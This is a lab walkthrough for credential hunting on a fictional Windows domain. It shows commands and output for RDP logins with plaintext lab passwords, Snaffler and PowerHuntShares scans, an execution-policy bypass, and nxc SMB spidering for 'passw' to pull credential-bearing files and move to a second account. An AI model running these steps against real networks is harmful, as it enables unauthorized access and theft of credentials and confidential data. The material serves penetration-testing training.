## Credential Hunting in Network Shares

1. connect the to target machine using rdp as `mendres`.

```
xfreerdp /v:$target_ip /u:mendres /p:Inlanefreight2025!
```

<p align="center">
  <img src="screenshots/mario-endres-rdp.png" alt="mario-endres-rdp.png" width="1000">
</p>

2. check if the windows machine is domain-joined using cmd.

```
C:\Users\mendres>systeminfo | findstr /B /C:"Domain"
```

output:
```
Domain:                    inlanefreight.local  
```

if it displays `WORKGROUP`, the machine is not domain-joined.

3. go to the directory where [Snaffler](https://github.com/SnaffCon/Snaffler) and [PowerHuntShares](https://github.com/NetSPI/PowerHuntShares) is already installed.

```
PS C:\Users\mendres> cd C:\Users\Public

PS C:\Users\Public> ls
```

output:
```
    Directory: C:\Users\Public


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-r---         5/1/2025  12:36 PM                Documents
d-r---         5/1/2025  12:36 PM                Music
d-r---         5/1/2025  12:36 PM                Pictures
d-----         5/1/2025  11:37 AM                PowerHuntShares
d-r---         5/1/2025  12:36 PM                Videos
-a----         5/1/2025  11:36 AM         491520 Snaffler.exe
```

4. use snaffler to identify accessible network shares and search for interesting files.

```
PS C:\Users\Public> .\Snaffler.exe -v data -o .\snaffler.log
```

`-v data` - display findings only.

`-o` - save output to a log file.

output:
```
I snaffled 'til the snafflin was done.
```

5. analyze the snaffler output.

<p align="center">
  <img src="screenshots/snaffler-log.png" alt="snaffler-log.png" width="1000">
</p>

snaffler detected an `AdministratorPassword` in  `C:\Windows\Panther\unattend.xml`, but it is masked as:

```
<AdministratorPassword>*SENSITIVE*DATA*DELETED*</AdministratorPassword>
```

nothing useful here...

6. run powerhuntshares setup commands.

```
PS C:\Users\mendres> cd C:\Users\Public\PowerHuntShares\

PS C:\Users\Public\PowerHuntShares> Set-ExecutionPolicy -Scope Process Bypass

Execution Policy Change
The execution policy helps protect you from scripts that you do not trust. Changing the execution
policy might expose you to the security risks described in the about_Execution_Policies help topic
at https:/go.microsoft.com/fwlink/?LinkID=135170. Do you want to change the execution policy?
[Y] Yes  [A] Yes to All  [N] No  [L] No to All  [S] Suspend  [?] Help (default is "N"): y

PS C:\Users\Public\PowerHuntShares> Import-Module .\PowerHuntShares.psm1
```

7. run powerhuntshares.

```
PS C:\Users\Public\PowerHuntShares> Invoke-HuntSMBShares -Threads 100 -OutputDirectory C:\Users\Public
```

output:
<p align="center">
  <img src="screenshots/powerhuntshares-result.png" alt="powerhuntshares-result.png" width="1000">
</p>

nothing useful here...

8. crawl the `it` share as `mendres`.

```
nxc smb $target_ip -u mendres -p 'Inlanefreight2025!' --spider it --content --pattern "passw"
```

output:
```
SMB         10.129.15.116   445    DC01             //10.129.15.116/it/Tools/split_tunnel.txt [lastm:'2025-05-01 13:26' size:224 offset:224 pattern:'passw']
```

9. download `split-tunnel.txt`.

```
nxc smb $target_ip -u mendres -p 'Inlanefreight2025!' --share it --get-file 'Tools\split_tunnel.txt' ./split_tunnel.txt
```

output:
```
SMB         10.129.15.116   445    DC01             [+] File "Tools\split_tunnel.txt" was downloaded to "./split_tunnel.txt"
```

10. read `split-tunnel.txt`.

```
cat split_tunnel.txt
```

11. connect to the target machine using rdp as `jbader`.

```
xfreerdp /v:$target_ip /u:jbader /p:ILovePower333###
```

12. crawl the `hr` share as `jbader`.

```
nxc smb $target_ip -u jbader -p 'ILovePower333###' --spider hr --content --pattern "passw"
```

output:
```
SMB         10.129.15.88    445    DC01             //10.129.15.88/HR/Confidential/Onboarding_Docs_132.txt [lastm:'2025-05-01 13:33' size:1167 offset:1167 pattern:'passw']                                                                                                                                                     
SMB         10.129.15.88    445    DC01             //10.129.15.88/HR/Public/Onboarding_Docs_485.docx [lastm:'2025-05-01 12:23' size:2091 offset:2091 pattern:'passw']
```

13. download `Onboarding_Docs_132.txt`.

```
nxc smb $target_ip -u jbader -p 'ILovePower333###' --share hr --get-file 'Confidential\Onboarding_Docs_132.txt' ./Onboarding_Docs_132.txt
```

output:
```
SMB         10.129.15.88    445    DC01             [+] File "Confidential\Onboarding_Docs_132.txt" was downloaded to "./Onboarding_Docs_132.txt"
```

14. read `Onboarding_Docs_132.txt`.

```
cat Onboarding_Docs_132.txt
```